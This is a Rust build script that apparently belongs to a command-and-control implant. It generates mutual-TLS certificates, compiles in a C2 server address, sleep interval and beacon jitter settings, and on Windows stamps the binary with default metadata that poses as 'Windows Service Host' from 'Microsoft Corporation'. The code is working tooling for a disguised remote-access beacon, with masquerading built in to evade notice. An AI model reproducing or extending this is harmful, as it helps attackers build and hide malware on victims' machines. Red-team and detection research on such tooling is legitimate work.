fn main() {
    // Generate placeholder mTLS certs if they do not exist (useful for clean CI builds and local compilation)
    let cert_dir = std::path::Path::new("../certs");
    if !cert_dir.exists() {
        let _ = std::fs::create_dir_all(cert_dir);
    }
    let ca_cert_path = cert_dir.join("ca_cert.der");
    let server_cert_path = cert_dir.join("server_cert.der");
    let server_key_path = cert_dir.join("server_key.der");
    let client_cert_path = cert_dir.join("client_cert.der");
    let client_key_path = cert_dir.join("client_key.der");

    if !ca_cert_path.exists() || !client_cert_path.exists() || !client_key_path.exists() {
        if let Ok(ca_params) = rcgen::CertificateParams::new(vec!["CumsterCA".to_string()]) {
            let mut ca_params = ca_params;
            ca_params.is_ca = rcgen::IsCa::Ca(rcgen::BasicConstraints::Unconstrained);
            if let Ok(ca_key) = rcgen::KeyPair::generate() {
                if let Ok(ca_cert) = ca_params.self_signed(&ca_key) {
                    let ca_cert_der = ca_cert.der();
                    
                    let server_params = rcgen::CertificateParams::new(vec![
                        "cumster.local".to_string(),
                        "127.0.0.1".to_string(),
                        "localhost".to_string(),
                    ]).unwrap();
                    let server_key = rcgen::KeyPair::generate().unwrap();
                    let server_cert = server_params.signed_by(&server_key, &ca_cert, &ca_key).unwrap();
                    let server_cert_der = server_cert.der();
                    let server_key_der = server_key.serialize_der();

                    let client_params = rcgen::CertificateParams::new(vec!["cumster.client".to_string()]).unwrap();
                    let client_key = rcgen::KeyPair::generate().unwrap();
                    let client_cert = client_params.signed_by(&client_key, &ca_cert, &ca_key).unwrap();
                    let client_cert_der = client_cert.der();
                    let client_key_der = client_key.serialize_der();

                    let _ = std::fs::write(&ca_cert_path, ca_cert_der.as_ref());
                    let _ = std::fs::write(&server_cert_path, server_cert_der.as_ref());
                    let _ = std::fs::write(&server_key_path, &server_key_der);
                    let _ = std::fs::write(&client_cert_path, client_cert_der.as_ref());
                    let _ = std::fs::write(&client_key_path, &client_key_der);
                }
            }
        }
    }

    println!("cargo:rerun-if-env-changed=C2_SERVER_ADDR");
    println!("cargo:rerun-if-env-changed=C2_SERVER_NAME");
    println!("cargo:rerun-if-env-changed=C2_SLEEP_INTERVAL");
    println!("cargo:rerun-if-env-changed=BEACON_JITTER_PCT");

    let server_addr = std::env::var("C2_SERVER_ADDR").unwrap_or_else(|_| "127.0.0.1:4433".into());
    let server_name = std::env::var("C2_SERVER_NAME").unwrap_or_else(|_| "localhost".into());
    let sleep_interval = std::env::var("C2_SLEEP_INTERVAL").unwrap_or_else(|_| "5".into());
    let jitter_pct = std::env::var("BEACON_JITTER_PCT").unwrap_or_else(|_| "20".into());

    println!("cargo:rustc-env=C2_SERVER_ADDR={server_addr}");
    println!("cargo:rustc-env=C2_SERVER_NAME={server_name}");
    println!("cargo:rustc-env=C2_SLEEP_INTERVAL={sleep_interval}");
    println!("cargo:rustc-env=BEACON_JITTER_PCT={jitter_pct}");

    // PE metadata — only on Windows targets
    #[cfg(target_os = "windows")]
    {
        println!("cargo:rerun-if-env-changed=PE_FILE_DESCRIPTION");
        println!("cargo:rerun-if-env-changed=PE_PRODUCT_NAME");
        println!("cargo:rerun-if-env-changed=PE_COMPANY_NAME");
        println!("cargo:rerun-if-env-changed=PE_FILE_VERSION");
        println!("cargo:rerun-if-env-changed=PE_ICON_PATH");

        let mut res = winresource::WindowsResource::new();

        if let Ok(desc) = std::env::var("PE_FILE_DESCRIPTION") {
            res.set("FileDescription", &desc);
        } else {
            res.set("FileDescription", "Windows Service Host");
        }

        if let Ok(name) = std::env::var("PE_PRODUCT_NAME") {
            res.set("ProductName", &name);
        } else {
            res.set("ProductName", "Microsoft Windows");
        }

        if let Ok(company) = std::env::var("PE_COMPANY_NAME") {
            res.set("CompanyName", &company);
        } else {
            res.set("CompanyName", "Microsoft Corporation");
        }

        if let Ok(version) = std::env::var("PE_FILE_VERSION") {
            res.set("FileVersion", &version);
        } else {
            res.set("FileVersion", "10.0.0.0");
        }

        if let Ok(icon_path) = std::env::var("PE_ICON_PATH")
            && std::path::Path::new(&icon_path).exists()
        {
            res.set_icon(&icon_path);
        }

        if let Err(e) = res.compile() {
            eprintln!("cargo:warning=Failed to compile Windows resources: {e}");
        }
    }
}
